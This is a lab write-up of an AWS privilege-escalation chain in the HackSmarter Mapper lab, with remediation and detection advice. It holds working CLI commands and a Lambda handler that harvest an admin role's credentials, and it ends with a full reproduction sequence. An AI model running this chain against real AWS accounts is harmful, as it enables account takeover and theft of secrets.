# HackSmarter — Mapper (Medium) — OSCP-Style Writeup

| Field | Value |
|---|---|
| Lab | HackSmarter — Mapper (Medium) |
| Platform | AWS (IAM, Lambda, Secrets Manager) |
| Account | `706243847870` |
| Region | `us-east-1` |
| Starting principal | `arn:aws:iam::706243847870:user/cg-pentest-lab` |
| Final principal | `arn:aws:sts::706243847870:assumed-role/cg-LambdaAdminExecutionRole-lab/cg-mapper-privesc-lab` |
| Objective | Escalate from the provided IAM user to administrator and retrieve the lab flag |
| Result | **Flag retrieved: `HSM{44c9f2969e2b49e19c9575ec081608a9}`** |

> Credentials, access key IDs, secrets, and session tokens are redacted throughout this report. The lab flag is included because it is the requested objective.

---

## 1. Executive Summary

The lab provided long-term AWS access keys belonging to IAM user `cg-pentest-lab`. That user could not read S3, Lambda, or Secrets Manager, but it had `IAMReadOnlyAccess` plus an inline policy granting `iam:CreateAccessKey` against all IAM users (`arn:aws:iam::*:user/*`).

Account-wide IAM mapping showed 102 IAM users, 7 roles, no groups, and only two users with inline policies. One of those users, `cg-nfdhhmss-lab`, had a Lambda developer policy granting:

- `lambda:CreateFunction` on `*`
- `lambda:InvokeFunction` on `*`
- `iam:PassRole` on `arn:aws:iam::706243847870:role/cg-LambdaAdminExecutionRole-lab`

The target role trusted `lambda.amazonaws.com` and had the AWS-managed `AdministratorAccess` policy attached. This created a complete privilege-escalation path:

```text
cg-pentest-lab
  └─ iam:CreateAccessKey on all users
       └─ cg-nfdhhmss-lab
            └─ lambda:CreateFunction + lambda:InvokeFunction + iam:PassRole
                 └─ cg-LambdaAdminExecutionRole-lab (AdministratorAccess)
                      └─ Secrets Manager secret cg-admin-flag-lab
                           └─ HSM{44c9f2969e2b49e19c9575ec081608a9}
```

Exploitation required four API steps:

1. Create a new access key for `cg-nfdhhmss-lab` using the starting user's `iam:CreateAccessKey` permission.
2. Create a Lambda function with the admin execution role attached.
3. Invoke the Lambda; its handler returned the execution role's temporary STS credentials.
4. Use the temporary admin credentials to read the `cg-admin-flag-lab` secret from AWS Secrets Manager.

The lab was left in its original state after the flag was recorded: the Lambda function, its CloudWatch log group, and the created access key were deleted.

---

## 2. Scope and Initial Access

### 2.1 Provided credentials

The starting access key pair was supplied in `~/HackSmarter/mapper/keys.txt`. An isolated AWS CLI profile named `mapper` was created using those keys, with `us-east-1` as the default region.

```bash
export AWS_CONFIG_FILE=$HOME/HackSmarter/mapper/.aws/config
export AWS_SHARED_CREDENTIALS_FILE=$HOME/HackSmarter/mapper/.aws/credentials
export PATH=/tmp/awscli-bin:$PATH

aws sts get-caller-identity --profile mapper
```

Result (`recon/01_whoami.json`):

```json
{
    "UserId": "AIDA2I33J427CQCXAOSRM",
    "Account": "706243847870",
    "Arn": "arn:aws:iam::706243847870:user/cg-pentest-lab"
}
```

The supplied keys therefore mapped to IAM user `cg-pentest-lab` in account `706243847870`.

### 2.2 Verifying the starting user's permissions

The following IAM read operations were available because the user held `IAMReadOnlyAccess`:

```bash
aws iam get-user --user-name cg-pentest-lab --profile mapper
aws iam list-attached-user-policies --user-name cg-pentest-lab --profile mapper
aws iam list-user-policies --user-name cg-pentest-lab --profile mapper
aws iam list-groups-for-user --user-name cg-pentest-lab --profile mapper
aws iam get-user-policy --user-name cg-pentest-lab \
  --policy-name cg-pentest-create-access-key-lab --profile mapper
```

Attached managed policy (`recon/03_attached_policies.json`):

```json
{
  "AttachedPolicies": [
    {
      "PolicyName": "IAMReadOnlyAccess",
      "PolicyArn": "arn:aws:iam::aws:policy/IAMReadOnlyAccess"
    }
  ]
}
```

No groups were attached (`recon/05_groups.json`). The only inline policy was `cg-pentest-create-access-key-lab` (`recon/06_own_inline_policy.json`):

```json
{
  "UserName": "cg-pentest-lab",
  "PolicyName": "cg-pentest-create-access-key-lab",
  "PolicyDocument": {
    "Version": "2012-10-17",
    "Statement": [
      {
        "Action": "iam:CreateAccessKey",
        "Effect": "Allow",
        "Resource": "arn:aws:iam::*:user/*"
      }
    ]
  }
}
```

This was the first key observation: although the user was presented as low-privileged, it could create a new access key for any IAM user. That is effectively an impersonation primitive for every other user in the account.

### 2.3 Direct service-access checks

As `cg-pentest-lab`, direct access to common data stores was denied:

- `aws s3 ls --profile mapper` → `AccessDenied` on `s3:ListAllMyBuckets`.
- `aws secretsmanager list-secrets --profile mapper --region us-east-1` → `AccessDeniedException` on `secretsmanager:ListSecrets`.
- `aws lambda list-functions --profile mapper --region us-east-1` → `AccessDeniedException` on `lambda:ListFunctions`.

`aws iam simulate-principal-policy` also evaluated `s3:ListAllMyBuckets`, `secretsmanager:ListSecrets`, and `lambda:ListFunctions` as `implicitDeny`.

Direct data access was therefore not the intended path. The attack surface was IAM itself.

---

## 3. Enumeration

### 3.1 Dumping account authorization details

`get-account-authorization-details` returned all users, roles, groups, policies, and their attached/inline policy documents in one JSON document:

```bash
aws iam get-account-authorization-details --profile mapper > recon/aad.json
```

Summary:

```bash
jq '{users:(.UserDetailList|length), roles:(.RoleDetailList|length),
     groups:(.GroupDetailList|length), policies:(.Policies|length)}' recon/aad.json
```

```json
{
  "users": 102,
  "roles": 7,
  "groups": 0,
  "policies": 8
}
```

The account had 102 IAM users, 7 roles, 0 groups, and 8 managed policies. Only two users had inline policies:

```bash
jq -r '.UserDetailList[]
       | select((.UserPolicyList|length)>0)
       | "\(.UserName)\t\(.UserPolicyList|map(.PolicyName)|join(","))"' recon/aad.json
```

```text
cg-nfdhhmss-lab	cg-lambda-developer-policy-lab
cg-pentest-lab	cg-pentest-create-access-key-lab
```

Flattening every inline policy action produced only four distinct actions across the account (`recon/21_all_inline_actions.tsv`):

| User | Inline policy | Action |
|---|---|---|
| `cg-nfdhhmss-lab` | `cg-lambda-developer-policy-lab` | `iam:PassRole` |
| `cg-nfdhhmss-lab` | `cg-lambda-developer-policy-lab` | `lambda:CreateFunction` |
| `cg-nfdhhmss-lab` | `cg-lambda-developer-policy-lab` | `lambda:InvokeFunction` |
| `cg-pentest-lab` | `cg-pentest-create-access-key-lab` | `iam:CreateAccessKey` |

User attached-policy frequency:

```text
100  AmazonEC2ReadOnlyAccess
100  AmazonS3ReadOnlyAccess
  1  IAMReadOnlyAccess
```

No user had `AdministratorAccess` directly attached. The 100 non-pentest, non-candidate users only held S3/EC2 read-only policies and their inline policy list was empty. There were no permission boundaries on any user.

### 3.2 Candidate user policy

`cg-nfdhhmss-lab` had no attached managed policies and no existing access keys. Its only permission source was the inline policy shown below (`recon/07_candidate_policy.json`):

```json
{
  "UserName": "cg-nfdhhmss-lab",
  "Attached": [],
  "Inline": [
    {
      "PolicyName": "cg-lambda-developer-policy-lab",
      "PolicyDocument": {
        "Version": "2012-10-17",
        "Statement": [
          {
            "Action": [
              "lambda:CreateFunction",
              "lambda:InvokeFunction"
            ],
            "Effect": "Allow",
            "Resource": "*"
          },
          {
            "Action": "iam:PassRole",
            "Effect": "Allow",
            "Resource": "arn:aws:iam::706243847870:role/cg-LambdaAdminExecutionRole-lab"
          }
        ]
      }
    }
  ]
}
```

This was the escalation capability: the user could create and invoke a Lambda function and could pass `cg-LambdaAdminExecutionRole-lab` to it.

### 3.3 Target role analysis

```bash
jq '.RoleDetailList[] | select(.RoleName=="cg-LambdaAdminExecutionRole-lab")
    | {RoleName, TrustPolicy:.AssumeRolePolicyDocument,
       Attached:[.AttachedManagedPolicies[].PolicyName], Inline:[.RolePolicyList[]?]}' \
    recon/aad.json
```

Result (`recon/08_admin_role.json`):

- Trust policy: `sts:AssumeRole` allowed for service principal `lambda.amazonaws.com`.
- Attached managed policy: `AdministratorAccess`.
- Inline policies: none.

Three roles carried `AdministratorAccess`:

1. `cg-LambdaAdminExecutionRole-lab` — trusted by `lambda.amazonaws.com`; directly passable by `cg-nfdhhmss-lab`.
2. `CourseStackAwsLabRole` — trusted by the external lab control plane `arn:aws:iam::662863940582:role/CourseStackAwsLabControlPlane`.
3. `OrganizationAccountAccessRole` — trusted by management account `992382618926`.

The last two are platform/management roles and were not passable with the available permissions. The reachable admin role was `cg-LambdaAdminExecutionRole-lab`.

### 3.4 Automated graph analysis with PrincipalMapper

PrincipalMapper (`pmapper`) was installed in a temporary virtual environment. On Python 3.14, the installed version failed on an outdated `collections` import; the dependency was patched in the temporary environment:

```python
# Before
from collections import Mapping, MutableMapping, OrderedDict
# After
from collections import OrderedDict
from collections.abc import Mapping, MutableMapping
```

The graph was created with PMapper storage inside the lab directory:

```bash
export PMAPPER_STORAGE=$HOME/HackSmarter/mapper/.pmapper
/tmp/mapper-pmapper-venv/bin/pmapper --profile mapper graph create \
  --exclude-regions il-central-1 me-central-1 me-south-1
```

PMapper logged authorization failures when probing CloudFormation stacks because `cg-pentest-lab` has no CloudFormation permissions. It still completed the IAM graph and reported:

```text
Graph Data for Account:  706243847870
  # of Nodes:              109 (3 admins)
  # of Edges:              102
  # of Groups:             0
  # of (tracked) Policies: 11
```

The 102 edges consisted of:

- 101 edges of the form `user/cg-pentest-lab can create access keys to authenticate as user/<name>`.
- 1 edge: `user/cg-nfdhhmss-lab can use Lambda to create a new function with arbitrary code, then pass and access role/cg-LambdaAdminExecutionRole-lab`.

This independently confirmed the manual mapping and identified the single useful escalation endpoint out of 102 users (`recon/11_pmapper_graph_create.txt`).

---

## 4. Exploitation

### 4.1 Step 1 — Become `cg-nfdhhmss-lab` via `iam:CreateAccessKey`

The starting user had `iam:CreateAccessKey` on all users. `cg-nfdhhmss-lab` had no existing access keys, so a second key did not conflict with the service quota.

```bash
aws iam create-access-key --user-name cg-nfdhhmss-lab --profile mapper \
  > .aws/cg-nfdhhmss-lab-key.json
```

The response contained a new `AccessKeyId` and `SecretAccessKey`; both were stored in a `0600` file and never printed. Redacted metadata (`recon/12_created_key_metadata.txt`):

```text
UserName=cg-nfdhhmss-lab
AccessKeyId=AKIA2I33... (redacted)
Status=Active
CreateDate=2026-12-20T18:31:17+00:00
```

The new key was loaded into a separate AWS CLI profile named `dev`:

```bash
aws configure set aws_access_key_id "$AK" --profile dev
aws configure set aws_secret_access_key "$SK" --profile dev
aws configure set region us-east-1 --profile dev
```

IAM changes are eventually consistent; the first `sts get-caller-identity` immediately after creation returned `InvalidClientTokenId`. After approximately 8 seconds, the new key authenticated successfully (`recon/13_dev_identity.json`):

```json
{
    "UserId": "AIDA2I33J427BGLBFZG2N",
    "Account": "706243847870",
    "Arn": "arn:aws:iam::706243847870:user/cg-nfdhhmss-lab"
}
```

### 4.2 Step 2 — Confirm the candidate's direct access is limited

Before creating the Lambda, direct access as `cg-nfdhhmss-lab` was tested and denied (`recon/14_dev_direct_permissions_denied.txt`):

- `aws secretsmanager list-secrets --profile dev --region us-east-1` → `AccessDeniedException`.
- `aws iam list-roles --profile dev` → `AccessDenied`.
- `aws lambda list-functions --profile dev --region us-east-1` → `AccessDeniedException`.

The candidate could not directly read secrets or enumerate roles. Its value was solely the ability to create and invoke Lambda functions while passing the admin role.

### 4.3 Step 3 — Create a Lambda credential-harvesting payload

A minimal handler was created at `lambda/lambda_function.py`. When AWS Lambda runs a function, it injects the execution role's temporary STS credentials into environment variables. The handler returns those values to the caller:

```python
import os


def lambda_handler(event, context):
    """Return the execution role's temporary credentials to the caller."""
    return {
        "statusCode": 200,
        "access_key_id": os.environ.get("AWS_ACCESS_KEY_ID"),
        "secret_access_key": os.environ.get("AWS_SECRET_ACCESS_KEY"),
        "session_token": os.environ.get("AWS_SESSION_TOKEN"),
        "region": os.environ.get("AWS_REGION"),
    }
```

Package the function:

```bash
cd ~/HackSmarter/mapper/lambda
zip -q function.zip lambda_function.py
```

### 4.4 Step 4 — Create the function with the admin role attached

The `--role` argument is the critical point: supplying the admin role here exercises `iam:PassRole` on `cg-LambdaAdminExecutionRole-lab`.

```bash
ACCOUNT=706243847870

aws lambda create-function \
  --function-name cg-mapper-privesc-lab \
  --description "Mapper lab privilege escalation proof of concept" \
  --runtime python3.12 \
  --role "arn:aws:iam::${ACCOUNT}:role/cg-LambdaAdminExecutionRole-lab" \
  --handler lambda_function.lambda_handler \
  --zip-file fileb://lambda/function.zip \
  --timeout 15 \
  --profile dev --region us-east-1
```

The function was created successfully (`recon/15_lambda_create_summary.json`):

```json
{
  "FunctionName": "cg-mapper-privesc-lab",
  "FunctionArn": "arn:aws:lambda:us-east-1:706243847870:function:cg-mapper-privesc-lab",
  "Runtime": "python3.12",
  "Role": "arn:aws:iam::706243847870:role/cg-LambdaAdminExecutionRole-lab",
  "State": "Pending"
}
```

Operational note: `aws lambda wait function-active` failed with `AccessDenied` on `lambda:GetFunctionConfiguration` because `cg-nfdhhmss-lab` did not have that read permission. The function was invoked directly instead, with a short retry loop to handle the brief `Pending` state.

### 4.5 Step 5 — Invoke the function and harvest role credentials

```bash
aws lambda invoke \
  --function-name cg-mapper-privesc-lab \
  --cli-binary-format raw-in-base64-out \
  --payload '{}' \
  .aws/lambda-invoke-output.json \
  --profile dev --region us-east-1
```

Invocation succeeded on the first attempt (`recon/16_lambda_invoke_meta.json`):

```json
{
    "StatusCode": 200,
    "ExecutedVersion": "$LATEST"
}
```

The response body contained temporary credentials. Values were not printed to the report; shape validation (`recon/16_lambda_output_summary.json`) confirmed:

```json
{
  "access_key_id_len": 20,
  "secret_access_key_len": 40,
  "session_token_len": 1036,
  "region": "us-east-1"
}
```

Those values were loaded into a third CLI profile named `loot`:

```bash
aws configure set aws_access_key_id "$LAMBDA_AK" --profile loot
aws configure set aws_secret_access_key "$LAMBDA_SK" --profile loot
aws configure set aws_session_token "$LAMBDA_TOKEN" --profile loot
aws configure set region us-east-1 --profile loot

aws sts get-caller-identity --profile loot
```

The returned identity confirmed that the Lambda was running as the administrator role (`recon/17_loot_identity.json`):

```json
{
    "UserId": "AROA2I33J427OQ3C54IRK:cg-mapper-privesc-lab",
    "Account": "706243847870",
    "Arn": "arn:aws:sts::706243847870:assumed-role/cg-LambdaAdminExecutionRole-lab/cg-mapper-privesc-lab"
}
```

### 4.6 Step 6 — Confirm administrator access

Using the `loot` profile (assumed role `cg-LambdaAdminExecutionRole-lab`), the following succeeded (`recon/18_admin_verification.txt`):

- `aws iam list-users --profile loot` returned all 102 IAM users.
- `aws iam list-attached-role-policies --role-name cg-LambdaAdminExecutionRole-lab --profile loot` returned `AdministratorAccess`.
- `aws s3api list-buckets --profile loot` returned no buckets.
- `aws lambda list-functions --profile loot --region us-east-1` listed the newly created function.

The role was genuinely functioning as an account administrator.

---

## 5. Flag Retrieval

With admin access, Secrets Manager was queried in `us-east-1`:

```bash
aws secretsmanager list-secrets --profile loot --region us-east-1
```

The account contained one secret (`recon/19_secretsmanager_list.json`):

```json
{
  "Name": "cg-admin-flag-lab",
  "ARN": "arn:aws:secretsmanager:us-east-1:706243847870:secret:cg-admin-flag-lab-FFVAxJ",
  "Description": "Administrative access verification flag",
  "LastChangedDate": "2026-12-20T13:15:36.182000-05:00"
}
```

The secret value was retrieved with:

```bash
aws secretsmanager get-secret-value \
  --secret-id cg-admin-flag-lab \
  --profile loot --region us-east-1
```

`SecretString` (`recon/20_flag_value.txt`):

```text
HSM{44c9f2969e2b49e19c9575ec081608a9}
```

---

## 6. Post-Exploitation Resource Sweep

A short administrator-level sweep was performed to determine whether the flag existed in any other common location (`recon/22_admin_resource_sweep.txt`):

| Service / check | Result |
|---|---|
| Secrets Manager (`us-east-1`) | One secret: `cg-admin-flag-lab` |
| S3 | No buckets |
| EC2 (`us-east-1`) | No instances |
| SSM Parameter Store (`us-east-1`) | No parameters |
| CloudFormation (`us-east-1`) | No stacks returned |
| Lambda (`us-east-1`) | Only the test function created during exploitation |
| CloudWatch Logs (`us-east-1`) | Only `/aws/lambda/cg-mapper-privesc-lab` created by the test function |

The Secrets Manager secret was the only flag location. The 100 users with S3/EC2 read-only access had no buckets or instances to inspect, so those identities did not provide an alternate path.

---

## 7. Findings and Remediation

### Finding 1 — Over-permissive `iam:CreateAccessKey` on the starting IAM user

**Affected principal:** `cg-pentest-lab`

**Evidence:** `recon/06_own_inline_policy.json`

```json
{
  "Action": "iam:CreateAccessKey",
  "Effect": "Allow",
  "Resource": "arn:aws:iam::*:user/*"
}
```

**Impact:** The user could mint long-term credentials for any of the other 101 IAM users. In practice, `iam:CreateAccessKey` is equivalent to full impersonation of every reachable user and bypasses the intended "read-only" boundary. It enabled the pivot into `cg-nfdhhmss-lab`.

**Remediation:**

- Do not grant `iam:CreateAccessKey` on a wildcard resource.
- If key issuance is required for a specific break-glass workflow, scope the `Resource` to named users and enforce a condition (for example, MFA and source IP or VPC restrictions).
- Prefer IAM Identity Center or role assumption with MFA over long-term access-key creation.
- Alert on `CreateAccessKey` calls where the caller is not an approved IAM administrator.
- Use IAM Access Analyzer to identify unused or overly broad credentials and permissions.

### Finding 2 — `iam:PassRole` on an administrative role combined with Lambda function creation

**Affected principal:** `cg-nfdhhmss-lab`

**Evidence:** `recon/07_candidate_policy.json`

```json
[
  {
    "Action": ["lambda:CreateFunction", "lambda:InvokeFunction"],
    "Effect": "Allow",
    "Resource": "*"
  },
  {
    "Action": "iam:PassRole",
    "Effect": "Allow",
    "Resource": "arn:aws:iam::706243847870:role/cg-LambdaAdminExecutionRole-lab"
  }
]
```

**Impact:** The user could create an arbitrary Lambda function and attach an administrator role to it, then invoke that function to run code as administrator. The `iam:PassRole` action is a direct privilege-escalation primitive when combined with any compute-creating action (Lambda, EC2, ECS, CodeBuild, Glue, and others).

**Remediation:**

- Scope `iam:PassRole` to the exact non-privileged execution roles a principal is expected to use.
- Add the `iam:PassedToService` condition to restrict which AWS service can receive the role.
- Deny `iam:PassRole` for any role carrying administrative permissions.
- Do not combine `lambda:CreateFunction` with `iam:PassRole` for non-administrative users.
- Enforce permission boundaries or SCPs that prevent Lambda functions from receiving admin policies.
- Alert when `CreateFunction` or `UpdateFunctionConfiguration` is called with a role that has administrative policies attached.

### Finding 3 — Administrative policy attached to a Lambda execution role

**Affected role:** `cg-LambdaAdminExecutionRole-lab`

**Evidence:** `recon/08_admin_role.json`

The role trusted `lambda.amazonaws.com` and had the AWS-managed `AdministratorAccess` policy attached.

**Impact:** Any Lambda function that could use this role executed with full account administrator rights. A low-privileged user with `iam:PassRole` could read Secrets Manager values, enumerate IAM, and modify or delete resources.

**Remediation:**

- Replace `AdministratorAccess` with a least-privilege execution policy containing only the permissions the function needs.
- For a simple function, usually only CloudWatch Logs permissions plus specific read-only actions are required.
- Use separate execution roles per function and environment.
- Enforce permission boundaries that cap Lambda execution roles below administrator.
- Review all service roles and execution roles for wildcard or admin policies.

### Finding 4 — No permission boundaries or privilege-escalation guardrails

**Evidence:** `recon/aad.json` — zero users had a `PermissionsBoundary`.

**Impact:** Even after the individual policy mistakes were introduced, no account-level guardrail prevented the chain. A permission boundary or SCP could have blocked the `CreateAccessKey → Lambda PassRole → admin` path regardless of the per-user inline policies.

**Remediation:**

- Apply permission boundaries to non-administrative users and roles.
- Use SCPs to deny dangerous action combinations such as `iam:PassRole` on privileged roles and `iam:CreateAccessKey` on `*`.
- Use IAM Access Analyzer, AWS Config rules, and CloudTrail alerts to detect the escalation prerequisites.
- Periodically run a privilege-escalation graph tool such as PrincipalMapper and review edges from low-privileged users to admin roles.

---

## 8. Detection Opportunities

The following CloudTrail events would expose this chain in a monitored account:

1. `CreateAccessKey` for an IAM user other than the caller, especially from a principal whose role is read-only or audit-related.
2. `CreateFunction` specifying `cg-LambdaAdminExecutionRole-lab` (or any role with administrator policies).
3. A subsequent `Invoke` of a newly created Lambda function by the same principal.
4. `GetSecretValue` on `cg-admin-flag-lab` from an assumed-role session named after a newly created function.
5. `PutRolePolicy`, `AttachRolePolicy`, or other IAM changes that would have been possible with the stolen administrator credentials.

Suggested detections:

- EventBridge rule or GuardDuty finding for `CreateAccessKey` by non-admin principals.
- Alert on `iam:PassRole` + `lambda:CreateFunction` in the same principal's activity window.
- Tag roles with `privileged=true` and alert whenever `PassRole` targets a tagged role.
- CloudTrail Insights or a SIEM correlation rule for "new Lambda function with admin role → secret retrieval".

---

## 9. Cleanup

The following resources were created during exploitation and were deleted after the flag was captured (`recon/23_cleanup.txt`):

| Resource | Cleanup action | Verification |
|---|---|---|
| Lambda function `cg-mapper-privesc-lab` | `aws lambda delete-function --function-name cg-mapper-privesc-lab --profile loot --region us-east-1` | Returned `StatusCode: 204`; `list-functions` returned no functions |
| CloudWatch log group `/aws/lambda/cg-mapper-privesc-lab` | `aws logs delete-log-group --log-group-name /aws/lambda/cg-mapper-privesc-lab --profile loot --region us-east-1` | `describe-log-groups` returned no matching groups |
| Access key created for `cg-nfdhhmss-lab` | `aws iam delete-access-key --user-name cg-nfdhhmss-lab --access-key-id "$AKID" --profile loot` | `list-access-keys` returned no keys |
| Temporary AWS CLI profiles / temp credential files | Removed after cleanup | The provided `keys.txt` remains the only lab credential file |

No `.png`, `.jpg`, or other image files were created during this assessment.

---

## 10. MITRE ATT&CK Mapping

| Technique | ID | Application |
|---|---|---|
| Valid Accounts: Cloud Accounts | T1078.004 | Used the newly minted credentials for `cg-nfdhhmss-lab` |
| Account Manipulation: Additional Cloud Credentials | T1098.001 | `iam:CreateAccessKey` created a new long-term access key for another user |
| Serverless Execution | T1648 | Created and invoked a Lambda function to execute code under the admin execution role |
| Account Discovery: Cloud Account | T1087.004 | Enumerated IAM users, roles, groups, and policies with `IAMReadOnlyAccess` |

---

## 11. Lessons Learned

- IAM "read-only" access is not harmless: read access to IAM exposes every principal's permissions and trust relationships, which is all that is needed to map privilege-escalation paths.
- A single `iam:CreateAccessKey` permission on a wildcard resource can turn an audit user into an impersonation primitive for the entire account.
- `iam:PassRole` must be treated as a privileged action. When combined with `lambda:CreateFunction`, it allows arbitrary code execution under the passed role.
- AWS Lambda execution roles should never carry `AdministratorAccess`; execution roles are code, not administrators.
- Mapping the account as a graph (PrincipalMapper or equivalent) makes the dangerous edge obvious among 100+ principals. Reading policies one at a time would likely miss it.
- Cleanup matters: the created access key and Lambda function were removed after confirming the flag.

---

## 12. References

- AWS IAM — Granting a user permissions to pass a role to an AWS service: <https://docs.aws.amazon.com/IAM/latest/UserGuide/id_roles_use_passrole.html>
- AWS IAM — CreateAccessKey API: <https://docs.aws.amazon.com/IAM/latest/APIReference/API_CreateAccessKey.html>
- AWS Lambda — Execution role permissions: <https://docs.aws.amazon.com/lambda/latest/dg/lambda-intro-execution-role.html>
- NCC Group — PrincipalMapper (PMapper): <https://github.com/nccgroup/PMapper>
- Rhino Security Labs — AWS IAM Privilege Escalation: Methods and Mitigation: <https://rhinosecuritylabs.com/aws/aws-privilege-escalation-methods-mitigation/>
- HackSmarter Mapper writeup — localhostdotexe: <https://github.com/localhostdotexe/mapper-medium-writeup>
- HackSmarter Mapper writeup — Masum Billah: <https://medium.com/@masum1419/mapper-medium-hack-smarter-f49b35c7ab81>
- HackSmarter lab page: <https://www.hacksmarter.org/courses/d4c6b154-23be-44ee-b15b-4efb860e053f/take>

---

## Appendix A — Evidence Index

All paths are relative to `~/HackSmarter/mapper/`. A packaged copy of the report, reconnaissance evidence, Lambda payload, and PMapper graph is provided as `Mapper-Evidence.zip`.

| File | Description |
|---|---|
| `recon/01_whoami.json` | Initial STS caller identity for `cg-pentest-lab` |
| `recon/02_get_user.json` | IAM user record |
| `recon/03_attached_policies.json` | `IAMReadOnlyAccess` attachment |
| `recon/04_inline_policies.json` | Inline policy name for starting user |
| `recon/05_groups.json` | No IAM groups |
| `recon/06_own_inline_policy.json` | `iam:CreateAccessKey` on `arn:aws:iam::*:user/*` |
| `recon/07_candidate_policy.json` | Lambda + PassRole policy for `cg-nfdhhmss-lab` |
| `recon/08_admin_role.json` | Trust policy and `AdministratorAccess` on the Lambda role |
| `recon/09_all_roles_summary.json` | Summary of all 7 roles and admin attachments |
| `recon/10_candidate_existing_keys.json` | No existing access keys for the candidate |
| `recon/11_pmapper_graph_create.txt` | Full PrincipalMapper graph output and all 102 edges |
| `recon/12_created_key_metadata.txt` | Redacted metadata for the newly created access key |
| `recon/13_dev_identity.json` | STS identity confirming `cg-nfdhhmss-lab` |
| `recon/14_dev_direct_permissions_denied.txt` | Direct Secrets Manager/IAM/Lambda denials |
| `recon/15_lambda_create.json` | Raw `create-function` response |
| `recon/15_lambda_create_summary.json` | Redacted Lambda creation summary |
| `recon/16_lambda_invoke_meta.json` | Invoke status (`200`, `$LATEST`) |
| `recon/16_lambda_output_summary.json` | Credential field lengths (values redacted) |
| `recon/17_loot_identity.json` | Assumed-role admin identity |
| `recon/18_admin_verification.txt` | Admin `list-users`, role policy, S3, Lambda checks |
| `recon/19_secretsmanager_list.json` | Secret metadata for `cg-admin-flag-lab` |
| `recon/20_flag.json` | Raw `get-secret-value` response |
| `recon/20_flag_value.txt` | Extracted flag |
| `recon/21_all_inline_actions.tsv` | Flattened action map for all inline policies |
| `recon/22_admin_resource_sweep.txt` | SSM, EC2, CloudFormation, CloudWatch sweep |
| `recon/23_cleanup.txt` | Cleanup actions and verification |
| `recon/aad.json` | Full `get-account-authorization-details` export (102 users) |
| `recon/users.txt` | Sorted list of 102 IAM user names |
| `recon/roles.txt` | Sorted list of 7 IAM role names |
| `lambda/lambda_function.py` | Credential-harvesting Lambda handler |
| `lambda/function.zip` | Lambda deployment package |
| `.pmapper/706243847870/` | PrincipalMapper graph storage |

---

## Appendix B — Minimal Reproduction Command Sequence

The sequence below assumes the `mapper` profile contains the starting credentials and that the profile is configured for `us-east-1`.

```bash
# 1. Confirm identity
aws sts get-caller-identity --profile mapper

# 2. Enumerate own IAM permissions
aws iam list-attached-user-policies --user-name cg-pentest-lab --profile mapper
aws iam list-user-policies --user-name cg-pentest-lab --profile mapper
aws iam get-user-policy --user-name cg-pentest-lab \
  --policy-name cg-pentest-create-access-key-lab --profile mapper

# 3. Dump account-wide IAM data
aws iam get-account-authorization-details --profile mapper > recon/aad.json

# 4. Identify inline-policy users
jq -r '.UserDetailList[]
       | select((.UserPolicyList|length)>0)
       | "\(.UserName)\t\(.UserPolicyList|map(.PolicyName)|join(","))"' recon/aad.json

# 5. Inspect the escalation candidate and admin role
jq '.UserDetailList[] | select(.UserName=="cg-nfdhhmss-lab") | .UserPolicyList' recon/aad.json
jq '.RoleDetailList[] | select(.RoleName=="cg-LambdaAdminExecutionRole-lab")' recon/aad.json

# 6. Mint a key for the candidate and configure profile "dev"
aws iam create-access-key --user-name cg-nfdhhmss-lab --profile mapper > .aws/cg-nfdhhmss-lab-key.json
AK=$(jq -r '.AccessKey.AccessKeyId' .aws/cg-nfdhhmss-lab-key.json)
SK=$(jq -r '.AccessKey.SecretAccessKey' .aws/cg-nfdhhmss-lab-key.json)
aws configure set aws_access_key_id "$AK" --profile dev
aws configure set aws_secret_access_key "$SK" --profile dev
aws configure set region us-east-1 --profile dev
aws sts get-caller-identity --profile dev

# 7. Package and create the Lambda with the admin execution role
cd lambda && zip -q function.zip lambda_function.py && cd ..
aws lambda create-function \
  --function-name cg-mapper-privesc-lab \
  --runtime python3.12 \
  --role arn:aws:iam::706243847870:role/cg-LambdaAdminExecutionRole-lab \
  --handler lambda_function.lambda_handler \
  --zip-file fileb://lambda/function.zip \
  --timeout 15 --profile dev --region us-east-1

# 8. Invoke and load returned STS credentials into profile "loot"
aws lambda invoke --function-name cg-mapper-privesc-lab \
  --cli-binary-format raw-in-base64-out --payload '{}' \
  .aws/lambda-invoke-output.json --profile dev --region us-east-1

aws configure set aws_access_key_id "$(jq -r .access_key_id .aws/lambda-invoke-output.json)" --profile loot
aws configure set aws_secret_access_key "$(jq -r .secret_access_key .aws/lambda-invoke-output.json)" --profile loot
aws configure set aws_session_token "$(jq -r .session_token .aws/lambda-invoke-output.json)" --profile loot
aws configure set region us-east-1 --profile loot

# 9. Confirm admin and retrieve the flag
aws sts get-caller-identity --profile loot
aws iam list-attached-role-policies --role-name cg-LambdaAdminExecutionRole-lab --profile loot
aws secretsmanager list-secrets --profile loot --region us-east-1
aws secretsmanager get-secret-value --secret-id cg-admin-flag-lab --profile loot --region us-east-1

# 10. Cleanup
aws lambda delete-function --function-name cg-mapper-privesc-lab --profile loot --region us-east-1
aws logs delete-log-group --log-group-name /aws/lambda/cg-mapper-privesc-lab --profile loot --region us-east-1
aws iam delete-access-key --user-name cg-nfdhhmss-lab --access-key-id "$AK" --profile loot
```
